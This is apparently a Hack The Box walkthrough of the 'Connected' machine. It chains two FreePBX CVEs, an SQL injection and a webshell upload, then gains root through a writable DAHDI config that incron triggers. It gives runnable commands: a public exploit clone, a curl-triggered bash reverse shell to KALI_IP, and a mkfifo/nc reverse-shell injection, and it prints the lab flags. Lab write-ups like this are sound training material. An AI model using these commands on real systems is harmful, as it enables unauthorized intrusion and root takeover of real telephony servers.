# Connected — Hack The Box

**OS:** Linux (CentOS/RHEL-based)  
**Difficulty:** Easy  
**IP:** 10.129.X.X  

---

## Summary

Connected is an Easy Linux machine running FreePBX, a popular open-source PBX management interface. The attack chain exploits two chained CVEs in FreePBX's Endpoint Manager: CVE-2025-57819 (unauthenticated SQL injection to create an admin account) and CVE-2025-61678 (authenticated file upload to deploy a PHP webshell). After getting a reverse shell as the `asterisk` service account, privilege escalation abuses a misconfigured `incron` rule that monitors a file for writes and triggers a DAHDI restart script running as root. Because the `asterisk` user owns `/etc/dahdi/init.conf` (which is sourced as a shell script during DAHDI initialization), injecting a reverse shell payload into it and triggering the incron event achieves root.

---

## Attack Chain

```
Nmap → Port 80/443 (FreePBX) + Port 22 (SSH)
  → CVE-2025-57819: SQLi creates admin account
    → CVE-2025-61678: File upload deploys PHP webshell
      → Reverse shell as asterisk
        → user.txt
          → incron watches dahdi_restart file
            → asterisk owns /etc/dahdi/init.conf
              → Inject reverse shell → trigger incron → root.txt
```

---

## Enumeration

### Port Scan

```bash
nmap -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | FreePBX |
| 443 | HTTPS | FreePBX |

### DNS Setup

```bash
echo "10.129.X.X connected.htb" | sudo tee -a /etc/hosts
```

Navigating to `http://connected.htb` reveals a FreePBX login page. The footer or admin panel may reveal the exact version.

---

## Initial Foothold — FreePBX CVE Chain

### CVE-2025-57819 + CVE-2025-61678 (Automated Exploit)

A public exploit chains both vulnerabilities:

```bash
git clone https://github.com/0xEhab/FreePBX-CVE-2025-57819-RCE
cd FreePBX-CVE-2025-57819-RCE
python3 e.py -t connected.htb
```

**What the exploit does, step by step:**

1. **CVE-2025-57819 — Unauthenticated SQL Injection:** The Endpoint Manager module has an unauthenticated endpoint vulnerable to SQL injection. The exploit uses this to INSERT a new admin user directly into the database
2. **CVE-2025-61678 — Authenticated File Upload:** Using the newly created admin credentials, the exploit uploads a PHP webshell through the Endpoint Manager's file upload functionality, bypassing file type restrictions
3. **Webshell Deployed:** The webshell is accessible at `http://connected.htb/webshell.php?cmd=<command>`

### Upgrading to a Reverse Shell

Set up a listener on Kali:

```bash
nc -lvnp 4444
```

Trigger the reverse shell via the webshell:

```bash
curl -L "http://connected.htb/webshell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/KALI_IP/4444+0>%261'"
```

We now have a shell as the `asterisk` user (the FreePBX service account).

---

## User Flag

```bash
cat /home/asterisk/user.txt
# a055b68f753c382b7748cd328925fba6
```

---

## Privilege Escalation — incron + DAHDI Init Script

### Discovery: incron Filesystem Watcher

`incron` is a filesystem event-based task scheduler (like `cron`, but triggered by inotify file events instead of time). Check the incron table:

```bash
cat /var/spool/incron/*.tab 2>/dev/null
# or
incrontab -l
```

The key rule found:

```
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
```

**Translation:** When the file `dahdi_restart` in `/var/spool/asterisk/sysadmin/` is written to and closed, `incron` automatically executes `/usr/sbin/sysadmin_dahdi_restart` **as root**.

### Analyzing the Trigger Chain

The `sysadmin_dahdi_restart` script runs:

```bash
/etc/init.d/dahdi restart
```

The DAHDI init script sources `/etc/dahdi/init.conf` as a shell configuration file:

```bash
. /etc/dahdi/init.conf
```

**Critical finding:** The file `/etc/dahdi/init.conf` is owned by the `asterisk` user, meaning we can write to it.

### The Exploit

Since `init.conf` is sourced (executed) as a shell script by a process running as root, we can inject any command into it.

**Step 1 — Start a listener on Kali:**

```bash
nc -lvnp 5555
```

**Step 2 — Inject reverse shell into init.conf:**

```bash
php -r 'file_put_contents("/etc/dahdi/init.conf", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc KALI_IP 5555 >/tmp/f\n");'
```

**Why use `php -r` instead of `echo`:** The `asterisk` user may not have a proper shell with redirect capabilities. Since FreePBX is a PHP application, the `php` binary is always available and `file_put_contents()` is a reliable way to write files.

**Why use `mkfifo` instead of `bash -i >&`:** The DAHDI init script runs under `/bin/sh`, not `/bin/bash`. The `mkfifo` named-pipe technique works across all POSIX shells, while `bash -i >& /dev/tcp/...` requires bash specifically.

**Step 3 — Trigger the incron event:**

```bash
touch /var/spool/asterisk/sysadmin/dahdi_restart
```

The `touch` command opens and closes the file, triggering the `IN_CLOSE_WRITE` event. This causes `incron` to execute `sysadmin_dahdi_restart` as root, which restarts DAHDI, which sources our poisoned `init.conf`, executing the reverse shell as root.

---

## Root Flag

```bash
whoami
# root

cat /root/root.txt
# 5ef7d9fc6f8a7e1a6ff784f82db306b7
```

---

## Flags

| Flag | Value | Location |
|------|-------|----------|
| user.txt | `a055b68f753c382b7748cd328925fba6` | `/home/asterisk/user.txt` |
| root.txt | `5ef7d9fc6f8a7e1a6ff784f82db306b7` | `/root/root.txt` |

---

## CVEs Used

| CVE | Component | Type | Description |
|-----|-----------|------|-------------|
| CVE-2025-57819 | FreePBX Endpoint Manager | Unauthenticated SQLi | SQL injection allows creating admin accounts without authentication |
| CVE-2025-61678 | FreePBX Endpoint Manager | Authenticated File Upload | Arbitrary file upload allows deploying PHP webshells as admin |

---

## Key Takeaways

- **FreePBX / VoIP Systems** — PBX systems are common in enterprise networks and frequently have web-based management interfaces with critical vulnerabilities. Always check for known CVEs
- **CVE Chaining** — Neither vulnerability alone gives RCE. The SQLi creates the admin account needed for the file upload. This is a common real-world pattern
- **incron (Inotify Cron)** — A lesser-known but powerful privilege escalation vector. Unlike traditional cron (time-based), incron triggers on filesystem events (create, write, delete, move). Check `/var/spool/incron/` and `/etc/incron.d/` for rules
- **DAHDI** — Digium Asterisk Hardware Device Interface, used for telephony hardware. Its init scripts source config files, making them potential injection points
- **File Ownership Matters** — The entire escalation hinged on `asterisk` owning `/etc/dahdi/init.conf`. Always check file ownership of config files referenced by privileged services (`ls -la`, `find / -user $(whoami) -type f 2>/dev/null`)
- **Shell Compatibility** — When injecting commands into init scripts that run under `/bin/sh`, use POSIX-compatible techniques (`mkfifo`) instead of bash-specific ones (`/dev/tcp`)
